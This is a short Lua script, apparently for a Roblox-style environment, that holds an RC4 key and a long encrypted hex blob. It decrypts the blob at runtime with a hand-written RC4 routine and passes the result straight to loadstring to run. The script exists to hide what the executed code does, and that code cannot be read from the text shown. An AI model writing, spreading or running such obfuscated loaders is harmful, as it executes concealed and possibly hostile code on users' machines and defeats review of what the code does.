--[[ ⚓ El Capitan on top ]]
local k="4b5f24f9a53fe15de1ad34621dcdd14be9aeb531bac00249bd691cb053a8652d"
local d="4ef435d4e110a6f55a2bd8cb4ddf90267f3f12c70fc1de7ad9d03b9a118a18ac041442d298db0ac01d31fd50c653eccca936972c05c4d488780c89e6af99680dc0f3f767ee9265fda1f3f9a438a1d96bf68143365ca1544fc6da904e8076de36df347be25fcb900c548f16ac0e201a78adc2807adab5b464d4483e9bc0634f7be275882de183e41fd47326e08d41abd996b2459967a612540727f0baaae1c0fb3464d01c6555c9e573fca27e4eab6842d7f72525f74d6a98130e3e59915d20232d81588f754904375b1293f329d20706997f14bd1c9fffc56a23ed84cccdeb3449527bc38d879e626ff3e179673d8a7b3c124a06cb056b765ea3ca3d23705899a573394c378b10f42391d0b6d85147e09a67a4463b37164c2ee6c7597192097baecc717e830dd90691e8e54eae54529fa9bf3a50093dd8ef8a6d122d175f6a0dcd5af53911e2b301f4cc3aca5d39318d736a2f210b68ec5d44d9cfd5e23486b776a3ef47c5e1194dc6b62948115937aabac98b37cd582b5ba348a295fc1570b92fa5e61d1100cfb4d046b6c3edefc79b5745a198d249c2cd8a39febc06bd511fd5e9db9d533f51bde3e552553ec2f2685bb81f9182958d53bdc196b6ae01f4"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
